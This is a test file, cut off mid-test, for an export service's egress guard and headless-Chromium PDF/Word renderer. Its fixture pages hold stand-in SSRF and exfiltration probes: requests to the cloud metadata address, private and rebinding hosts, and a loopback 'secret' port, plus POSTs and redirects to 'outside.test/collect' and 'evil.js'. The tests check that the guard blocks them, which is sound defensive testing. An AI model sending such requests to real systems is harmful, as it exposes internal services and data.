// The export renderer (ops I-1313): its HTTP app with a fake renderer, the egress guard's HTTPS-only mode, then
// the real renderer in headless Chromium against a stand-in print page (test/fixtures/export-print.html) served on
// loopback, the one origin the guard trusts.
//
// Test network, as in render-guard.test.mjs: "outside.test" stands for a public site the print does not need.
// Its lookup answers a public address, and connections to it go to a local server that counts what reaches it.
// "rebind.test" resolves to 127.0.0.1. Every other name and address is resolved and connected for real, so a
// "secret" server on another loopback port is reached if the guard lets anything through.

import { after, before, describe, test } from 'node:test';
import assert from 'node:assert/strict';
import dns from 'node:dns/promises';
import fs from 'node:fs';
import http from 'node:http';
import https from 'node:https';
import net from 'node:net';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import * as pdfjs from 'pdfjs-dist/legacy/build/pdf.mjs';
import { strFromU8, unzipSync } from 'fflate';
import { GuardedBrowser } from '../guarded-browser.mjs';
import { startEgressProxy, trustedOriginKeys } from '../egress-guard.mjs';
import { createExportApp, documentProblem } from '../export-app.mjs';
import {
  chatLookStyles, DOCX_MAGIC, DOCX_TYPE, keepTogether, pageBreaks, PAGE_BREAK_BOOKMARK, rightToLeftTables, unsplitRows, WORD_LOOK,
  WordConverter, WordFailed,
} from '../export-docx.mjs';
import {
  createExportRenderer, exportGuardOptions, exportRequestAllowed, ExportBusy, ExportFailed, ExportTimeout, printOrigin,
  printPageUrl,
} from '../export-renderer.mjs';
import { makeSelfSignedP384Cert } from './fixtures/self-signed-cert.mjs';

const KEY = 'test-export-key-0123456789';
const FAKE_PUBLIC = '93.184.216.34';
const ROOT = path.dirname(path.dirname(fileURLToPath(import.meta.url)));
const PRINT_PAGE = fs.readFileSync(path.join(ROOT, 'test/fixtures/export-print.html'), 'utf8');
const KATEX_DIR = path.join(ROOT, 'node_modules/katex/dist');

function collectingLog() {
  const lines = [];
  const push = (...a) => lines.push(a.join(' '));
  return { lines, log: { info: push, warn: push, error: push, log: push } };
}

function listen(server) {
  return new Promise((resolve) => server.listen(0, '127.0.0.1', () => resolve(server.address().port)));
}

/** Each page's text runs, in the order the PDF draws them, joined by `separator`: one string per page. */
async function pdfPages(buffer, separator = '') {
  const task = pdfjs.getDocument({ data: new Uint8Array(buffer), isEvalSupported: false });
  const pdf = await task.promise;
  const pages = [];
  for (let n = 1; n <= pdf.numPages; n += 1) {
    const content = await (await pdf.getPage(n)).getTextContent();
    pages.push(content.items.map((item) => item.str).join(separator));
  }
  await task.destroy();
  return pages;
}

/** Every page's text runs, in the order the PDF draws them, joined by `separator`. */
async function pdfText(buffer, separator = '') {
  return (await pdfPages(buffer, separator)).join('\n');
}

// Compared without spaces and in compatibility form, so line breaks and Arabic presentation forms (the shaped
// letters a PDF may name) match the text the student saw.
const squash = (text) => text.normalize('NFKC').replace(/\s+/g, '');

// A right-to-left line's words come out of a PDF in drawing order (left to right on the page), and Chromium's
// text layer names the two letters of a lam ligature (لأ, لم) the other way round, so a copied word can read
// "األساسية" for "الأساسية" though the page shows it right. An Arabic paragraph is held when each of its words is
// in the text with the same letters: a word's key is its letters, sorted.
const words = (text) => text.normalize('NFKC').split(/[\s.,:;!?()"'\u060C\u061B\u061F]+/u).filter(Boolean);
const letterKey = (word) => [...word].sort().join('');

/** The words of `paragraph` missing from `text` (as letter keys, each used once). */
function missingWords(paragraph, text) {
  const pool = new Map();
  for (const word of words(text)) pool.set(letterKey(word), (pool.get(letterKey(word)) || 0) + 1);
  return words(paragraph).filter((word) => {
    const key = letterKey(word);
    if (!pool.get(key)) return true;
    pool.set(key, pool.get(key) - 1);
    return false;
  });
}

/** A Word file's main text (word/document.xml) and the names of the pictures in it. */
function docxParts(buffer) {
  const files = unzipSync(new Uint8Array(buffer));
  return {
    xml: strFromU8(files['word/document.xml']),
    media: Object.keys(files).filter((name) => name.startsWith('word/media/')),
  };
}

/** The paragraphs (<w:p>) of a Word file's main text, each as its XML. */
const docxParagraphs = (xml) => xml.split(/(?=<w:p>|<w:p )/).slice(1).map((p) => p.split('</w:p>')[0]);
/** A paragraph's text, from its runs. */
const paragraphText = (p) => [...p.matchAll(/<w:t(?: [^>]*)?>([^<]*)<\/w:t>/g)].map((m) => m[1]).join('');

const DOC = {
  title: 'Cell biology',
  language: 'en',
  outputs: [{ kind: 'answer', title: null, chunks: [{ type: 'response', content: 'Mitochondria make ATP.' }] }],
};

const ENGLISH = [
  'Photosynthesis turns light into chemical energy in the chloroplast.',
  'The roots of a quadratic are $x = \\frac{-b \\pm \\sqrt{b^2 - 4ac}}{2a}$ for any real coefficients.',
  'Mass and energy are linked:',
  '$$E = mc^2$$',
  'Each paragraph of the answer must reach the page, the last one included.',
];

const ARABIC = [
  'الخلية هي الوحدة الأساسية للحياة في جميع الكائنات الحية.',
  'تنتج الميتوكوندريا الطاقة على شكل جزيئات ATP داخل الخلية.',
  'تحتوي النواة على المادة الوراثية التي تتحكم في نشاط الخلية.',
];

// What the web app's Markdown draws for a cheat sheet's other parts, a drawn timeline (a diagram the page draws in
// place of a picture), a picture, and a control the page hides.
const PIXEL = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==';
const WORD_PARTS = `<h2>Units</h2>
<table><thead><tr><th>Quantity</th><th>Unit</th></tr></thead><tbody><tr><td>Velocity</td><td>m/s</td></tr></tbody></table>
<ul><li>Speed is a scalar.</li><li>Velocity is a vector.</li></ul>
<pre><code>v = d / t</code></pre>
<figure class="timeline"><div style="padding:8px;border:1px solid #999">1687: Newton's Principia</div>
<div style="padding:8px;border:1px solid #999">1905: Special relativity</div></figure>
<p><img src="${PIXEL}" width="40" height="40" alt=""></p>
<div><button class="print-visible"><img src="${PIXEL}" width="48" height="27" alt="A picture the chat opens in a viewer"></button>
<button>Copy</button></div>
<div style="display:none">Hidden control</div>`;

describe('documentProblem', () => {
  test('accepts a document of outputs, an answer key among them', () => {
    assert.equal(documentProblem({ document: DOC }), null);
    const key = { kind: 'answer_key', title: 'Answers', chunks: [{ type: 'response', content: '1. B' }] };
    assert.equal(documentProblem({ document: { ...DOC, outputs: [...DOC.outputs, key] } }), null);
  });
  test('refuses a URL in place of outputs, unknown kinds, empty lists and chunks with no type', () => {
    assert.match(documentProblem({ url: 'http://169.254.169.254/' }), /document/);
    assert.match(documentProblem({ document: { ...DOC, outputs: [] } }), /outputs/);
    assert.match(documentProblem({ document: { ...DOC, outputs: [{ kind: 'html', chunks: [] }] } }), /kind/);
    assert.match(documentProblem({ document: { ...DOC, outputs: [{ kind: 'answer', chunks: ['<b>x</b>'] }] } }), /chunk/);
    assert.match(documentProblem({ document: { ...DOC, title: 'x'.repeat(301) } }), /title/);
    assert.match(documentProblem({ document: { ...DOC, direction: 'up' } }), /direction/);
  });
});

describe('printPageUrl, printOrigin and exportRequestAllowed', () => {
  test('appends a language tag, English for anything else', () => {
    assert.equal(printPageUrl('https://app.youlearn.ai/export-print/', 'ar'), 'https://app.youlearn.ai/export-print/ar');
    assert.equal(printPageUrl('https://app.youlearn.ai/export-print', '../../x'), 'https://app.youlearn.ai/export-print/en');
    assert.equal(printPageUrl('https://app.youlearn.ai/export-print?x=1', 'pt-BR'), 'https://app.youlearn.ai/export-print/pt-BR');
  });
  test('names loopback print pages', () => {
    assert.equal(printOrigin('http://localhost:3000/export-print').loopback, true);
    assert.equal(printOrigin('http://localhost:3000/export-print').port, 3000);
    assert.equal(printOrigin('https://app.youlearn.ai/export-print').loopback, false);
    assert.equal(printOrigin('file:///etc/passwd'), null);
    // What the HTTPS-only egress guard lets the service open: https on 443, or a page on this machine.
    assert.equal(printOrigin('https://app.youlearn.ai/export-print').reachable, true);
    assert.equal(printOrigin('http://localhost:3000/export-print').reachable, true);
    assert.equal(printOrigin('http://app.youlearn.ai/export-print').reachable, false);
    assert.equal(printOrigin('https://app.youlearn.ai:8443/export-print').reachable, false);
  });
  test('the page may load its own origin, the anatomy library and HTTPS images, nothing else', () => {
    const origin = 'https://app.youlearn.ai';
    const allowed = (url, resourceType) => exportRequestAllowed({ url, resourceType }, origin);
    assert.equal(allowed('https://app.youlearn.ai/_next/static/app.js', 'script'), true);
    assert.equal(allowed('https://cdn.example.org/cell.png', 'image'), true);
    const library = 'https://d2jpcwnwu6hsey.cloudfront.net/anatomy';
    assert.equal(allowed(`${library}/atlas-v2/atlas.js`, 'script'), true);
    assert.equal(allowed(`${library}/atlas-v2/heart.webp`, 'fetch'), true);
    assert.equal(allowed(`${library}/../other/a.js`, 'script'), false);
    assert.equal(allowed(`${library}.evil/a.js`, 'script'), false);
    assert.equal(allowed('https://d2jpcwnwu6hsey.cloudfront.net.evil.test/anatomy/a.js', 'script'), false);
    assert.equal(allowed('http://d2jpcwnwu6hsey.cloudfront.net/anatomy/a.js', 'script'), false);
    assert.equal(allowed('https://cdn.example.org/track', 'fetch'), false);
    assert.equal(allowed('https://cdn.example.org/a.js', 'script'), false);
    assert.equal(allowed('https://cdn.example.org/f.woff2', 'font'), false);
    assert.equal(allowed('https://cdn.example.org/', 'document'), false);
    assert.equal(allowed('http://cdn.example.org/cell.png', 'image'), false);
    assert.equal(allowed('https://cdn.example.org:8443/cell.png', 'image'), false);
    assert.equal(allowed('https://app.youlearn.ai.evil.test/x.js', 'script'), false);
    assert.equal(allowed('not a url', 'image'), false);
  });
});

// The export app on a loopback port over `render` (ops I-3811). It counts the renders started and the answers
// finished, and records each restart with the answers finished by then. `options` go to createExportApp.
async function servedExportApp(render, options = {}) {
  const { log } = collectingLog();
  let restarted;
  const seen = { rendered: 0, finished: 0, restarts: [], restarted: new Promise((resolve) => { restarted = resolve; }) };
  seen.server = http.createServer(createExportApp({
    key: KEY,
    log,
    ...options,
    restart: (state) => {
      seen.restarts.push({ ...state, finished: seen.finished });
      restarted();
    },
    render: (...args) => {
      seen.rendered += 1;
      return render(...args);
    },
  }));
  seen.server.on('request', (_req, res) => res.once('finish', () => { seen.finished += 1; }));
  seen.port = await listen(seen.server);
  seen.post = (signal) => fetch(`http://127.0.0.1:${seen.port}/render-pdf`, {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'x-api-key': KEY },
    body: JSON.stringify({ document: DOC }),
    signal,
  });
  seen.close = () => {
    seen.server.closeAllConnections();
    seen.server.close();
  };
  return seen;
}

describe('export app', () => {
  let server;
  let port;
  const calls = [];
  let behaviour = 'ok';

  async function post(body, headers = { 'x-api-key': KEY }, format = 'pdf', at = port) {
    const response = await fetch(`http://127.0.0.1:${at}/render-${format}`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', ...headers },
      body: JSON.stringify(body),
    });
    const type = response.headers.get('content-type') || '';
    return {
      status: response.status,
      headers: response.headers,
      body: type.includes('application/json') ? await response.json() : Buffer.from(await response.arrayBuffer()),
    };
  }

  before(async () => {
    const { log } = collectingLog();
    const app = createExportApp({
      key: KEY,
      log,
      render: async (doc, format) => {
        calls.push({ doc, format });
        if (behaviour === 'busy') throw new ExportBusy();
        if (behaviour === 'timeout') throw new ExportTimeout(10);
        if (behaviour === 'failed') throw new ExportFailed('draw', 'page_failed');
        const file = format === 'docx' ? Buffer.concat([DOCX_MAGIC, Buffer.from('test')]) : Buffer.from('%PDF-1.7 test');
        return { file, diagrams: 2, imagesFailed: 0, blocked: 1, ms: 5 };
      },
    });
    server = http.createServer(app);
    port = await listen(server);
  });
  after(() => server.close());

  test('refuses a request without the key, or with a wrong one, before rendering', async () => {
    const before = calls.length;
    assert.equal((await post({ document: DOC }, {})).status, 401);
    assert.equal((await post({ document: DOC }, { 'x-api-key': 'wrong' })).status, 401);
    assert.equal(calls.length, before);
  });

  test('refuses everything when no key is configured', async () => {
    const { log } = collectingLog();
    const open = http.createServer(createExportApp({ key: '', log, render: async () => assert.fail('rendered') }));
    const openPort = await listen(open);
    try {
      const response = await fetch(`http://127.0.0.1:${openPort}/render-pdf`, {
        method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ document: DOC }),
      });
      assert.equal(response.status, 503);
    } finally {
      open.close();
    }
  });

  test('answers the PDF bytes, uncached, with counts in headers', async () => {
    behaviour = 'ok';
    const answer = await post({ document: DOC });
    assert.equal(answer.status, 200);
    assert.equal(answer.headers.get('content-type'), 'application/pdf');
    assert.equal(answer.headers.get('cache-control'), 'no-store');
    assert.equal(answer.body.toString(), '%PDF-1.7 test');
    assert.equal(answer.headers.get('x-export-diagrams'), '2');
    assert.equal(answer.headers.get('x-export-blocked'), '1');
    assert.equal(calls.at(-1).format, 'pdf');
  });

  test('answers a Word file of the same document on /render-docx', async () => {
    behaviour = 'ok';
    const answer = await post({ document: DOC }, { 'x-api-key': KEY }, 'docx');
    assert.equal(answer.status, 200);
    assert.equal(answer.headers.get('content-type'), DOCX_TYPE);
    assert.equal(answer.headers.get('cache-control'), 'no-store');
    assert.ok(answer.body.subarray(0, 4).equals(DOCX_MAGIC));
    assert.deepEqual(calls.at(-1), { doc: DOC, format: 'docx' });
    assert.equal((await post({ document: DOC }, {}, 'docx')).status, 401);
  });

  test('a bad document is 400 and never renders', async () => {
    const before = calls.length;
    assert.equal((await post({ url: 'http://127.0.0.1:1/' })).status, 400);
    assert.equal(calls.length, before);
  });

  test('busy, timeout and failure map to 503, 504 and 500 with codes only', async () => {
    behaviour = 'busy';
    const busy = await post({ document: DOC });
    assert.equal(busy.status, 503);
    assert.equal(busy.headers.get('retry-after'), '5');
    behaviour = 'timeout';
    const late = await post({ document: DOC });
    assert.equal(late.status, 504);
    assert.equal(late.body.code, 'deadline');
    behaviour = 'failed';
    const failed = await post({ document: DOC });
    assert.equal(failed.status, 500);
    assert.deepEqual(failed.body, { success: false, error: 'Export failed', stage: 'draw', code: 'page_failed' });
  });

  // An app whose renders end as `outcomes` say, in turn (ops I-3811): 'ok', 'busy', 'unreachable', 'failed', or a
  // function called when the render starts that returns one of those or a promise of one. `options`: the app's
  // unreachableLimit and drainLimitMs.
  function restartingApp(outcomes, options = {}) {
    return servedExportApp(async () => {
      const next = outcomes.shift();
      const outcome = await (typeof next === 'function' ? next() : next);
      if (outcome === 'busy') throw new ExportBusy();
      if (outcome === 'unreachable') throw new ExportFailed('load', 'unreachable');
      if (outcome === 'failed') throw new ExportFailed('draw', 'page_failed');
      return { file: Buffer.from('%PDF-1.7 test'), diagrams: 0, imagesFailed: 0, blocked: 0, ms: 5 };
    }, options);
  }

  // A render that runs until the test ends it: `outcome` is what the render calls, `started` resolves when it starts
  // and `end(outcome)` ends it.
  function heldRender() {
    const held = {};
    held.started = new Promise((resolve) => {
      held.outcome = () => {
        resolve();
        return new Promise((end) => { held.end = end; });
      };
    });
    return held;
  }

  test('an export that cannot reach the print page answers 500 unreachable, then the instance restarts', { timeout: 5_000 }, async () => {
    const app = await restartingApp(['unreachable']);
    try {
      const answer = await post({ document: DOC }, { 'x-api-key': KEY }, 'pdf', app.port);
      assert.equal(answer.status, 500);
      assert.deepEqual(answer.body, { success: false, error: 'Export failed', stage: 'load', code: 'unreachable' });
      await app.restarted;
      assert.deepEqual(app.restarts, [{ running: 0, finished: 1 }]);
    } finally {
      app.close();
    }
  });

  test('the restart counts unreachable exports in a row: any export that ran in between starts the count again', { timeout: 5_000 }, async () => {
    const app = await restartingApp(['unreachable', 'ok', 'unreachable', 'failed', 'unreachable', 'busy', 'unreachable'], {
      unreachableLimit: 2,
    });
    try {
      const statuses = [];
      for (let n = 0; n < 6; n += 1) statuses.push((await app.post()).status);
      assert.deepEqual(statuses, [500, 200, 500, 500, 500, 503]);
      assert.equal(app.restarts.length, 0, 'restarted before two in a row');
      // A busy answer ran nothing: the export before it and the one after it are two in a row.
      assert.equal((await app.post()).status, 500);
      await app.restarted;
      assert.equal(app.restarts.length, 1);
    } finally {
      app.close();
    }
  });

  test('a due restart waits for an export still running, which answers in full; a new export meanwhile is busy', { timeout: 5_000 }, async () => {
    const healthy = heldRender();
    const app = await restartingApp([healthy.outcome, 'unreachable', 'ok']);
    try {
      const running = app.post();
      await healthy.started;
      assert.equal((await app.post()).status, 500);
      const refused = await app.post();
      assert.equal(refused.status, 503);
      assert.equal((await refused.json()).code, 'busy');
      assert.equal(app.rendered, 2, 'an export started after the restart was due');
      assert.equal(app.restarts.length, 0, 'restarted with an export still running');
      healthy.end('ok');
      const answer = await running;
      assert.equal(answer.status, 200);
      assert.equal(Buffer.from(await answer.arrayBuffer()).toString(), '%PDF-1.7 test');
      await app.restarted;
      // Once: after all three answers, the running one's included.
      assert.deepEqual(app.restarts, [{ running: 0, finished: 3 }]);
    } finally {
      app.close();
    }
  });

  test('a due restart waits for a running export no longer than its limit', { timeout: 5_000 }, async () => {
    const stuck = heldRender();
    const app = await restartingApp([stuck.outcome, 'unreachable'], { drainLimitMs: 50 });
    const stuckClosed = new Promise((resolve) => app.server.once('request', (_req, res) => res.once('close', resolve)));
    const leave = new AbortController();
    try {
      const running = app.post(leave.signal).catch(() => 'left');
      await stuck.started;
      assert.equal((await app.post()).status, 500);
      await app.restarted;
      assert.deepEqual(app.restarts, [{ running: 1, finished: 1 }]);
      leave.abort();
      assert.equal(await running, 'left');
      await stuckClosed;
      assert.equal(app.restarts.length, 1, 'restarted again when the last export left');
    } finally {
      app.close();
    }
  });

  test('a caller that left before its export failed unreachable still restarts the instance, once', { timeout: 5_000 }, async () => {
    const pending = heldRender();
    const app = await restartingApp([pending.outcome]);
    const closedOnServer = new Promise((resolve) => app.server.once('request', (_req, res) => res.once('close', resolve)));
    const leave = new AbortController();
    try {
      const leaving = app.post(leave.signal).catch(() => 'left');
      await pending.started;
      leave.abort();
      assert.equal(await leaving, 'left');
      await closedOnServer;
      pending.end('unreachable');
      await app.restarted;
      assert.deepEqual(app.restarts, [{ running: 0, finished: 0 }]);
    } finally {
      app.close();
    }
  });
});

// A fake public site: counts the connections that reach it and the plain HTTP requests among them (a TLS
// handshake starts with byte 0x16).
function countingServer() {
  const seen = { connections: 0, plainRequests: 0 };
  const server = net.createServer((socket) => {
    seen.connections += 1;
    socket.on('error', () => {});
    socket.once('data', (data) => {
      if (data[0] !== 0x16) seen.plainRequests += 1;
      socket.end('HTTP/1.1 200 OK\r\nContent-Length: 0\r\n\r\n');
    });
  });
  return { server, seen };
}

function fakeNetwork(outsidePort) {
  const lookup = async (host) => {
    if (host === 'outside.test') return [{ address: FAKE_PUBLIC, family: 4 }];
    if (host === 'rebind.test') return [{ address: '127.0.0.1', family: 4 }];
    return dns.lookup(host, { all: true, verbatim: true });
  };
  // Connections to outside.test go to the local counting server; the socket reports the public address it
  // stands for, so the guard's own peer check runs unchanged.
  const connect = (options) => {
    if (options.host !== 'outside.test') return net.connect(options);
    const socket = net.connect({ host: '127.0.0.1', port: outsidePort() });
    Object.defineProperty(socket, 'remoteAddress', { get: () => FAKE_PUBLIC });
    return socket;
  };
  return { lookup, connect };
}

describe('the egress guard, HTTPS-only (the export service)', () => {
  let page;
  let pagePort;
  let outside;
  let outsidePort;
  let secret;
  let secretPort;
  let secretHits = 0;
  let proxy;
  const guardLog = collectingLog();

  before(async () => {
    page = http.createServer((_req, res) => res.end('page'));
    pagePort = await listen(page);
    outside = countingServer();
    outsidePort = await listen(outside.server);
    secret = http.createServer((_req, res) => { secretHits += 1; res.end('secret'); });
    secretPort = await listen(secret);
    proxy = await startEgressProxy({
      ...fakeNetwork(() => outsidePort),
      log: guardLog.log,
      logHosts: false,
      httpsOnly: true,
      trusted: [{ host: '127.0.0.1', port: pagePort }],
    });
  });
  after(async () => {
    await proxy.close();
    page.close();
    outside.server.close();
    secret.close();
  });

  const get = (target) => new Promise((resolve) => {
    const req = http.request({ host: '127.0.0.1', port: proxy.port, method: 'GET', path: target }, (res) => {
      let body = '';
      res.on('data', (c) => { body += c; });
      res.on('end', () => resolve({ status: res.statusCode, body }));
    });
    req.on('error', () => resolve({ status: 0 }));
    req.end();
  });

  const tunnel = (target) => new Promise((resolve) => {
    const req = http.request({ host: '127.0.0.1', port: proxy.port, method: 'CONNECT', path: target });
    req.on('connect', (res, socket) => {
      const done = () => {
        socket.destroy();
        resolve(res.statusCode);
      };
      if (res.statusCode !== 200) return done();
      // The first byte of a TLS handshake, as a browser sends on an allowed tunnel: the outside server answers
      // it (countingServer), so the test reads its counts only after the byte has arrived.
      socket.on('error', done);
      socket.once('data', done);
      socket.once('close', done);
      return socket.write(Buffer.from([0x16, 0x03, 0x01]));
    });
    req.on('error', () => resolve(0));
    req.end();
  });

  test('trusted origin keys are an exact host and port', () => {
    const keys = trustedOriginKeys([{ host: 'LocalHost', port: 3000 }]);
    assert.ok(keys.has('localhost:3000'));
    assert.ok(!keys.has('localhost:3001'));
  });

  test('the trusted print origin is reached; another port on the same host is refused', async () => {
    assert.deepEqual(await get(`http://127.0.0.1:${pagePort}/`), { status: 200, body: 'page' });
    assert.equal((await get(`http://127.0.0.1:${secretPort}/`)).status, 403);
    assert.equal((await get(`http://localhost:${pagePort}/`)).status, 403);
    assert.equal(await tunnel(`127.0.0.1:${secretPort}`), 403);
    assert.equal(secretHits, 0);
  });

  test('internal addresses are refused on port 443 too', async () => {
    for (const target of [
      '127.0.0.1:443', '[::1]:443', '0.0.0.0:443', 'rebind.test:443', '169.254.169.254:443', 'metadata.google.internal:443',
      '10.0.0.1:443', '172.16.0.1:443', '192.168.1.1:443', '[fd00::1]:443', '[::ffff:127.0.0.1]:443',
    ]) {
      assert.equal(await tunnel(target), 403, target);
    }
  });

  test('an outside address is reached only over HTTPS on port 443', async () => {
    const before = { ...outside.seen };
    assert.equal((await get('http://outside.test/collect')).status, 403);
    assert.equal(await tunnel('outside.test:80'), 403);
    assert.equal(await tunnel('outside.test:8443'), 403);
    assert.equal(outside.seen.connections, before.connections);
    assert.equal(await tunnel('outside.test:443'), 200);
    assert.equal(outside.seen.connections, before.connections + 1);
    // The one connection that got through carried a TLS first byte, not a plain request.
    assert.equal(outside.seen.plainRequests, before.plainRequests);
  });

  test('refusal lines name a reason and no host', () => {
    const refusals = guardLog.lines.filter((l) => l.startsWith('[EGRESS_REFUSED]'));
    assert.ok(refusals.some((l) => l.includes('reason=port')));
    assert.ok(refusals.some((l) => l.includes('reason=scheme')));
    assert.ok(refusals.every((l) => l.endsWith('host=-')), refusals.join('\n'));
  });
});

// A print page that, besides drawing, tries to reach what a print never needs: the metadata server, a private
// address, a name that resolves to loopback, another loopback port (plain, HTTPS and WebSocket), and an outside
// site by fetch, script, frame, font and plain-http image. It reports what each attempt saw.
function probePage(secretPort) {
  return `<!doctype html><html><head><meta charset="utf-8"></head><body><main id="doc"></main><script>
    const attempt = (fn) => fn().then(() => 'reached', () => 'refused');
    const img = (src) => new Promise((resolve) => {
      const i = new Image(); i.onload = () => resolve('reached'); i.onerror = () => resolve('refused'); i.src = src;
    });
    const ws = (url) => new Promise((resolve) => {
      const s = new WebSocket(url); s.onopen = () => resolve('reached'); s.onerror = s.onclose = () => resolve('refused');
    });
    const frame = (src) => new Promise((resolve) => {
      const f = document.createElement('iframe'); f.onload = () => resolve('loaded'); f.src = src;
      document.body.append(f); setTimeout(() => resolve('timeout'), 3000);
    });
    window.__youlearnExportRender = async (doc) => {
      document.getElementById('doc').textContent = doc.outputs[0].chunks[0].content;
      const results = {
        metadata: await img('https://169.254.169.254/latest/meta-data.png'),
        private: await img('https://10.0.0.1/x.png'),
        rebind: await img('https://rebind.test/x.png'),
        loopbackHttp: await img('http://127.0.0.1:${secretPort}/leak.png'),
        loopbackHttps: await img('https://127.0.0.1:${secretPort}/leak.png'),
        loopbackWs: await ws('ws://127.0.0.1:${secretPort}/'),
        outsideFetch: await attempt(() => fetch('https://outside.test/collect', { method: 'POST', body: 'x', mode: 'no-cors' })),
        outsideScript: await attempt(() => new Promise((res, rej) => {
          const s = document.createElement('script'); s.onload = res; s.onerror = rej; s.src = 'https://outside.test/x.js';
          document.head.append(s);
        })),
        outsideFrame: await frame('https://outside.test/'),
        outsidePlainImage: await img('http://outside.test/x.png'),
        outsideFont: await attempt(() => new FontFace('X', 'url(https://outside.test/f.woff2)').load()),
      };
      await fetch('/probe-results', { method: 'POST', body: JSON.stringify(results) });
      return { diagrams: 0, imagesFailed: 0 };
    };
  </script></body></html>`;
}

// A print page whose own-origin requests (a script, a fetch, an image) answer with a redirect to somewhere a print
// may not go: an outside site over HTTPS on 443, and another loopback port. It reports what each attempt saw.
const REDIRECT_PAGE = `<!doctype html><html><head><meta charset="utf-8"></head><body><main id="doc"></main><script>
  const settle = (el, src) => new Promise((resolve) => {
    el.onload = () => resolve('reached'); el.onerror = () => resolve('refused'); el.src = src;
    if (el.tagName === 'SCRIPT') document.head.append(el);
  });
  window.__youlearnExportRender = async (doc) => {
    document.getElementById('doc').textContent = doc.outputs[0].chunks[0].content;
    const results = {
      script: await settle(document.createElement('script'), '/go-out.js'),
      fetched: await fetch('/go-out-fetch').then(() => 'reached', () => 'refused'),
      image: await settle(new Image(), '/img-out.png'),
    };
    await fetch('/probe-results', { method: 'POST', body: JSON.stringify(results) });
    return { diagrams: 0, imagesFailed: 0 };
  };
</script></body></html>`;

describe('export renderer in Chromium', { timeout: 180_000 }, () => {
  let browser;
  let page;
  let pagePort;
  let secret;
  let secretPort;
  let secretHits = 0;
  let outside;
  let outsidePort;
  let probeResults = null;
  const requested = [];
  const guardLog = collectingLog();

  before(async () => {
    secret = http.createServer((_req, res) => { secretHits += 1; res.end('secret'); });
    secret.on('upgrade', (_req, socket) => { secretHits += 1; socket.destroy(); });
    secretPort = await listen(secret);
    outside = countingServer();
    outsidePort = await listen(outside.server);
    page = http.createServer((req, res) => {
      requested.push(req.url);
      if (req.url === '/probe-results') {
        let body = '';
        req.on('data', (c) => { body += c; });
        req.on('end', () => { probeResults = JSON.parse(body); res.end(); });
        return;
      }
      if (req.url.startsWith('/assets/katex/')) {
        const file = path.join(KATEX_DIR, path.normalize(req.url.slice('/assets/katex/'.length)).replace(/^(\.\.[/\\])+/, ''));
        const types = { '.css': 'text/css', '.js': 'text/javascript', '.woff2': 'font/woff2' };
        if (!fs.existsSync(file)) return res.writeHead(404).end();
        res.setHeader('content-type', types[path.extname(file)] || 'application/octet-stream');
        return res.end(fs.readFileSync(file));
      }
      const redirects = {
        '/go-out.js': 'https://outside.test/evil.js',
        '/go-out-fetch': 'https://outside.test/collect',
        '/img-out.png': `http://127.0.0.1:${secretPort}/leak.png`,
      };
      if (redirects[req.url]) return res.writeHead(302, { location: redirects[req.url] }).end();
      res.setHeader('content-type', 'text/html; charset=utf-8');
      if (req.url.startsWith('/redirect/')) return res.end(REDIRECT_PAGE);
      if (req.url.startsWith('/probe/')) return res.end(probePage(secretPort));
      if (req.url.startsWith('/hang/')) return undefined; // never answers
      return res.end(PRINT_PAGE);
    });
    pagePort = await listen(page);
    browser = new GuardedBrowser({
      killable: true,
      log: guardLog.log,
      guard: {
        ...fakeNetwork(() => outsidePort),
        log: guardLog.log,
        logHosts: false,
        httpsOnly: true,
        trusted: [{ host: '127.0.0.1', port: pagePort }],
      },
    });
  });
  after(async () => {
    await Promise.all([browser.close(), word.close()]);
    page.closeAllConnections?.();
    page.close();
    secret.close();
    outside.server.close();
  });

  const word = new WordConverter();
  const renderer = (pathname, log, options) => createExportRenderer(browser, {
    printUrl: `http://127.0.0.1:${pagePort}${pathname}`, log, options, word,
  });

  test('an English answer with math and a diagram: every paragraph is in the PDF text', async () => {
    const { log, lines } = collectingLog();
    const doc = {
      title: 'Photosynthesis and the quadratic formula',
      language: 'en',
      outputs: [{
        kind: 'answer',
        title: null,
        chunks: [
          { type: 'response', content: ENGLISH.join('\n\n') },
          { type: 'whiteboard', content: 'Sunlight -> Chloroplast -> Glucose' },
        ],
      }],
    };
    const result = await renderer('/export-print', log)(doc);
    assert.equal(result.file.subarray(0, 5).toString(), '%PDF-');
    assert.equal(result.diagrams, 1);
    assert.equal(requested.filter((u) => u === '/export-print/en').length, 1);
    // The print page's own assets (KaTeX's style, script and fonts) come from its origin and are let through.
    for (const asset of ['/assets/katex/katex.min.css', '/assets/katex/katex.min.js', '/assets/katex/contrib/auto-render.min.js']) {
      assert.ok(requested.includes(asset), asset);
    }
    assert.ok(requested.some((u) => /^\/assets\/katex\/fonts\/KaTeX_[\w-]+\.woff2$/.test(u)), requested.join('\n'));
    assert.equal(result.blocked, 0);
    const text = squash(await pdfText(result.file));
    // The prose of every paragraph, the math as KaTeX drew it, and the diagram's labels.
    for (const paragraph of ENGLISH) {
      const prose = paragraph.replace(/\$\$[^$]*\$\$|\$[^$]*\$/g, ' ').trim();
      if (prose) for (const part of prose.split(/\s{2,}/)) assert.ok(text.includes(squash(part)), part);
    }
    assert.ok(text.includes('E=mc2'), 'display math');
    // KaTeX's glyphs, in the order it draws them (a fraction's numerator after its bar).
    for (const glyphs of ['x=', '−b±', '4ac', '2a']) assert.ok(text.includes(glyphs), `inline math ${glyphs}: ${text}`);
    for (const label of ['Sunlight', 'Chloroplast', 'Glucose']) assert.ok(text.includes(label), label);
    // Codes, counts and times only: neither the title nor the text reaches a log line.
    const ok = lines.find((l) => l.startsWith('[EXPORT] ok format=pdf outputs=1 diagrams=1 images_failed=0 blocked=0'));
    assert.ok(ok, lines.join('\n'));
    assert.ok(lines.every((l) => !l.includes('Photosynthesis') && !l.includes('Sunlight')));
  });

  test('the page draws in print media, so its print styles apply while it draws (a chart in a tab has a width)', async () => {
    // Codex review 1 (ops I-1313): drawn in screen media, a chart in a hidden tab panel had no width, never drew,
    // and the page waited out its deadline before printing.
    const doc = { title: 'Media', outputs: [{ kind: 'answer', title: null, chunks: [{ type: 'fixture-media', content: '' }] }] };
    for (const format of ['pdf', 'docx']) {
      const result = await renderer('/export-print', collectingLog().log)(doc, format);
